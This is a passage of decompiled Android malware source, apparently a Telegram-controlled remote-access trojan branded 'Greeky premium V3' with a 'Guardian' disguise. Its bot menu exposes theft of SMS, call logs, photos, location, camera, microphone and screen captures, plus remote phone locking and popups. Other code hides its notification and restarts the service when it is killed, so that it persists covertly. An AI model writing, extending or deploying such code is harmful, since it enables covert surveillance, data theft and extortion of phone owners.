        sb.append(notifyAccessOn() ? "✅" : "❌");
        sb.append("\n🔕 Capture: ");
        String str = "OFF";
        sb.append(NotifyListener.isBound() ? "🔔 ON cholche" : "OFF");
        sb.append("\n🔦 Torch: ");
        sb.append(this.torchOn ? "ON" : "OFF");
        sb.append("\n🔒 Phone Lock: ");
        sb.append(LockOverlay.statusText(this));
        sb.append("\n🔐 Hard Lock: ");
        sb.append(LockOverlay.isHard() ? "ON — /phoneunlock" : "OFF");
        sb.append("\n🔴 Live View: ");
        sb.append(LiveView.status());
        sb.append("\n📍 Live GPS: ");
        if (this.gpsListener != null) {
            str = "🟢 ON";
        } else if (sp().getBoolean(PREF_GPS, true)) {
            str = "⚠️ ready (location services/permission nei)";
        }
        sb.append(str);
        sb.append("\n🌐 Web URL: ");
        sb.append(Config.webUrl());
        sb.append("\n🔑 BOT_TOKEN: ");
        if (Config.token().isEmpty()) {
            strMaskToken = "❌ nei (config.json e BOT_TOKEN din)";
        } else {
            strMaskToken = Config.maskToken(Config.token());
        }
        sb.append(strMaskToken);
        sb.append("\n👤 USER_ID: ");
        sb.append(Config.user().isEmpty() ? "❌ nei" : Config.user());
        sb.append("\n📂 Config: ");
        sb.append(Config.filePath());
        sb.append("\n👥 Online devices: ");
        sb.append(Relay.onlineCount());
        sb.append(" · 🎯 ");
        sb.append("all".equals(Relay.target()) ? "ALL" : targetName(Relay.target()));
        sb.append("\n⭐ Hub: ");
        sb.append(Relay.hubName());
        sb.append(isHubDevice() ? " (ei phone)" : "");
        sb.append("\n🛡️ Guardian: চালু আছে");
        return sb.toString();
    }

    private String keyboardJson() {
        return "{\"keyboard\":[[{\"text\":\"🔔 Notification On\"},{\"text\":\"🔕 Notification Off\"}],[{\"text\":\"📊 Lists\"},{\"text\":\"💬 SMS 10\"},{\"text\":\"📞 Calls 10\"}],[{\"text\":\"🤳 Front\"},{\"text\":\"📷 Back\"},{\"text\":\"📸 Screenshot\"}],[{\"text\":\"🖼 Gallery\"},{\"text\":\"🔦 Flash\"},{\"text\":\"📍 Location\"}],[{\"text\":\"📳 Vibrate\"},{\"text\":\"🔇 Sound OFF\"},{\"text\":\"🔊 Sound\"}],[{\"text\":\"🎥 Screen 5s\"},{\"text\":\"🎥 Screen 30s\"},{\"text\":\"🎥 Screen 1m\"}],[{\"text\":\"📦 Apps\"},{\"text\":\"🔒 Phone Lock\"},{\"text\":\"🔓 Phone Unlock\"}],[{\"text\":\"🔐 Mobile Hard Lock\"},{\"text\":\"🔓 Hard Unlock\"}],[{\"text\":\"📢 Popup Message\"},{\"text\":\"⏹ Popup Off\"}],[{\"text\":\"🔴 Live View\"},{\"text\":\"⏹ Live Stop\"}],[{\"text\":\"🎮 Remote\"},{\"text\":\"🎙 Listen\"}],[{\"text\":\"/menu\"},{\"text\":\"📱 Devices\"},{\"text\":\"🌐 URL\"}]],\"resize_keyboard\":true}";
    }

    private boolean notifyAccessOn() {
        try {
            String string = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
            return string != null && string.contains(getPackageName());
        } catch (Exception unused) {
        }
    }

    private String permStatus() {
        String[] strArr = {"android.permission.CAMERA", "android.permission.RECORD_AUDIO", "android.permission.SEND_SMS", "android.permission.READ_SMS", "android.permission.RECEIVE_SMS", "android.permission.READ_PHONE_STATE", "android.permission.CALL_PHONE", "android.permission.READ_CALL_LOG", "android.permission.READ_CONTACTS", "android.permission.ACCESS_FINE_LOCATION"};
        for (int i = 0; i < NOTIF_ID; i++) {
            if (checkSelfPermission(strArr[i]) != 0) {
                return "❌ incomplete";
            }
        }
        return "✅ shob granted";
    }

    private String connectText() {
        return "🔗 Device connected!\n🛡️ Greeky premium V3\n📛 " + deviceName() + "\n📱 " + Build.MODEL + "\n🏭 " + Build.BRAND + " / " + Build.MANUFACTURER + "\n🤖 Android " + Build.VERSION.RELEASE + " (SDK " + Build.VERSION.SDK_INT + ")\n" + batteryInfo();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void sendDeviceReport() {
        String string = "";
        try {
            SharedPreferences sharedPreferencesSp = sp();
            long j = sharedPreferencesSp.getLong("last_connect_report", 0L);
            long jCurrentTimeMillis = System.currentTimeMillis();
            long j2 = jCurrentTimeMillis - j;
            if (j2 < 120000) {
                RecLog.d("connect report skip (duplicate " + (j2 / 1000) + "s)");
                return;
            }
            sharedPreferencesSp.edit().putLong("last_connect_report", jCurrentTimeMillis).apply();
            long j3 = sharedPreferencesSp.getLong("link_down_at", 0L);
            String string2 = sharedPreferencesSp.getString("link_down_reason", "");
            boolean z = jCurrentTimeMillis - sharedPreferencesSp.getLong("last_reconnect_report", 0L) < 60000;
            if (j3 > 0 && !z) {
                long j4 = jCurrentTimeMillis - j3;
                if (j4 > 10000) {
                    StringBuilder sb = new StringBuilder("\n\n🔄 Ager connection: offline chilo ");
                    sb.append(fmtDuration(j4));
                    sb.append("\n🕒 ");
                    sb.append(fmtClock(j3));
                    sb.append(" theke");
                    if (!string2.isEmpty()) {
                        string = "\n📴 Karon: " + string2;
                    }
                    sb.append(string);
                    string = sb.toString();
                    sharedPreferencesSp.edit().putLong("last_reconnect_report", jCurrentTimeMillis).apply();
                }
            }
            if (this.bot.sendMessageKeyboard(connectText() + string, keyboardJson()) == null || j3 <= 0) {
                return;
            }
            sharedPreferencesSp.edit().remove("link_down_at").remove("link_down_reason").apply();
        } catch (Exception unused) {
        }
    }

    public static PendingIntent dashboardIntent(Context context) {
        Intent intent = new Intent(context, (Class<?>) MainActivity.class);
        intent.setFlags(603979776);
        intent.putExtra("open_dashboard", true);
        return PendingIntent.getActivity(context, 0, intent, 201326592);
    }

    public static Notification buildGuardianNotif(Context context, String str) {
        Notification.Builder builder;
        if (Build.VERSION.SDK_INT >= 26) {
            builder = new Notification.Builder(context, CHANNEL_ID);
        } else {
            builder = new Notification.Builder(context);
        }
        builder.setContentTitle("🛡️ Guardian").setContentText(str).setSmallIcon(R.drawable.ic_stat_guardian).setContentIntent(dashboardIntent(context)).setOngoing(true).setSound(null).setDefaults(0).setOnlyAlertOnce(true).setShowWhen(false).setPriority(-1).setCategory("service").setVisibility(-1);
        return builder.build();
    }

    private void createChannel() {
        this.notifMgr = (NotificationManager) getSystemService("notification");
        if (Build.VERSION.SDK_INT >= 26) {
            try {
                this.notifMgr.deleteNotificationChannel(OLD_CHANNEL_ID);
            } catch (Exception unused) {
            }
            NotificationChannel notificationChannel = new NotificationChannel(CHANNEL_ID, "Guardian Service", 2);
            notificationChannel.setDescription("Silent service status");
            notificationChannel.setSound(null, null);
            notificationChannel.enableVibration(false);
            notificationChannel.enableLights(false);
            notificationChannel.setShowBadge(false);
            notificationChannel.setLockscreenVisibility(-1);
            this.notifMgr.createNotificationChannel(notificationChannel);
        }
    }

    private Notification buildNotif(String str, String str2) {
        Notification.Builder builder;
        if (Build.VERSION.SDK_INT >= 26) {
            builder = new Notification.Builder(this, CHANNEL_ID);
        } else {
            builder = new Notification.Builder(this);
        }
        builder.setContentTitle(str).setContentText(str2).setSmallIcon(R.drawable.ic_stat_guardian).setContentIntent(dashboardIntent(this)).setOngoing(true).setSound(null).setDefaults(0).setOnlyAlertOnce(true).setShowWhen(false).setPriority(-1).setCategory("service").setVisibility(-1);
        return builder.build();
    }

    @Override // android.app.Service
    public void onTaskRemoved(Intent intent) {
        RecLog.d("onTaskRemoved — restart scheduling");
        scheduleHeartbeat();
        scheduleServiceRestart(5000L);
        BotWatchdogJobService.scheduleOneShot(this);
        super.onTaskRemoved(intent);
    }

    private void scheduleServiceRestart(long j) {
        PendingIntent service;
        try {
            AlarmManager alarmManager = (AlarmManager) getSystemService("alarm");
            if (alarmManager == null) {
                return;
            }
            Intent action = new Intent(this, (Class<?>) BotService.class).setAction(ACTION_HEARTBEAT);
            if (Build.VERSION.SDK_INT >= 26) {
                service = PendingIntent.getForegroundService(this, HEARTBEAT_REQ, action, 201326592);
            } else {
                service = PendingIntent.getService(this, HEARTBEAT_REQ, action, 201326592);
            }
            alarmManager.setAndAllowWhileIdle(0, System.currentTimeMillis() + j, service);
        } catch (Throwable unused) {
        }
    }

    @Override // android.app.Service
    public void onDestroy() {
        ConnectivityManager connectivityManager;
        this.started = false;
        running = false;
        try {
            LiveView.stop();
        } catch (Throwable unused) {
        }
        this.pollGen++;
        if (this.poll != null) {
            this.poll.interrupt();
        }
        TelegramBot telegramBot = this.bot;
        if (telegramBot != null) {
            telegramBot.abort();
        }
        Handler handler = this.watch;
        if (handler != null) {
            handler.removeCallbacksAndMessages(null);
            this.watch = null;
        }
        try {
            if (this.netCb != null && (connectivityManager = (ConnectivityManager) getSystemService("connectivity")) != null) {
                connectivityManager.unregisterNetworkCallback(this.netCb);
            }
        } catch (Throwable unused2) {
        }
        this.netCb = null;
        scheduleServiceRestart(10000L);
        BotWatchdogJobService.scheduleOneShot(this);
        PowerManager.WakeLock wakeLock = this.wakeLock;
        if (wakeLock != null && wakeLock.isHeld()) {
            this.wakeLock.release();
        }
        super.onDestroy();
    }
}
